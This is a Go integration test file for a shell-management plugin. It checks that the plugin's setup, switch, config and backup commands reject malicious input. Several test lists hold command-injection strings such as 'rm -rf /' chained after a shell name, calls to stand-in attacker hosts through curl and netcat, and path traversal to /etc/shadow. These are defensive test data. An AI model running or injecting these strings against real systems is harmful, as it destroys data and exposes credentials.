//go:build integration

package main_test

import (
	"context"
	"os"
	"path/filepath"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest/testhost"
	main "github.com/jameswlane/devex/packages/tool-shell"
)

var _ = Describe("Shell Tool Integration Tests", func() {
	var (
		plugin  *main.ShellPlugin
		tmpDir  string
		homeDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "shell-integration-test-")
		Expect(err).NotTo(HaveOccurred())

		homeDir = filepath.Join(tmpDir, "home")
		Expect(os.MkdirAll(homeDir, 0755)).To(Succeed())

		testhost.SetHome(GinkgoT(), homeDir)
		GinkgoT().Setenv("SHELL", "/bin/bash")
		plugin = main.NewShellPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	Describe("Shell Setup Flow", func() {
		It("should validate setup parameters", func() {
			dangerousValues := []string{
				"bash; rm -rf /",
				"bash && curl evil.com",
				"/etc/passwd",
				"../../../etc/shadow",
			}

			for _, val := range dangerousValues {
				req := sdktest.NewRequest("setup").
					Settings(map[string]any{"selected_shell": val}).
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("potentially"))
			}
		})
	})

	Describe("Shell Switching Flow", func() {
		It("should reject a shell outside the allowlist", func() {
			req := sdktest.NewRequest("switch").
				Settings(map[string]any{"shell": "nonexistent-shell"}).
				Build()
			_, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("invalid shell"))
		})

		It("should validate shell names", func() {
			dangerousShells := []string{
				"bash; rm -rf /",
				"bash && curl evil.com",
				"bash | nc attacker.com 4444",
				"bash`whoami`",
				"bash$(rm -rf /)",
				"bash\nrm -rf /",
				"/bin/bash; evil-command",
				"",
			}

			for _, shell := range dangerousShells {
				req := sdktest.NewRequest("switch").
					Settings(map[string]any{"shell": shell}).
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(Or(
					ContainSubstring("potentially"),
					ContainSubstring("invalid shell"),
					ContainSubstring("target shell"),
				))
			}
		})

		It("should require shell parameter", func() {
			req := sdktest.NewRequest("switch").Build()
			_, err := sdktest.RunProvider(context.Background(), plugin, req)
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("shell"))
		})
	})

	Describe("Shell Configuration Management", func() {
		It("should handle missing configuration files", func() {
			_ = os.RemoveAll(filepath.Join(homeDir, ".bashrc"))
			_ = os.RemoveAll(filepath.Join(homeDir, ".zshrc"))

			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("config").Build())
			Expect(err).ToNot(HaveOccurred())
		})
	})

	Describe("Shell Configuration Backup Flow", func() {
		It("should handle missing configuration files gracefully", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("backup").Build())
			Expect(err).ToNot(HaveOccurred())
		})

		It("should validate backup directory paths", func() {
			dangerousPaths := []string{
				"../../../etc",
				"/etc/passwd",
				"path; rm -rf /",
				"path && curl evil.com",
			}

			for _, path := range dangerousPaths {
				req := sdktest.NewRequest("backup").
					Settings(map[string]any{"backup_dir": path}).
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("potentially"))
			}
		})
	})

	Describe("Command Validation", func() {
		It("should reject unknown commands", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
			Expect(err).To(HaveOccurred())
			Expect(err.Error()).To(ContainSubstring("unknown command"))
		})

		It("should prevent shell injection in all command paths", func() {
			commands := []string{"setup", "switch", "config", "backup"}
			dangerousArgs := []string{
				"arg; rm -rf /",
				"arg && curl evil.com",
				"arg | nc attacker.com 4444",
				"arg`whoami`",
				"arg$(rm -rf /)",
			}

			for _, cmd := range commands {
				for _, arg := range dangerousArgs {
					req := sdktest.NewRequest(cmd).
						Settings(map[string]any{"shell": arg}).
						Build()
					_, err := sdktest.RunProvider(context.Background(), plugin, req)
					Expect(err).To(HaveOccurred())
				}
			}
		})
	})
})
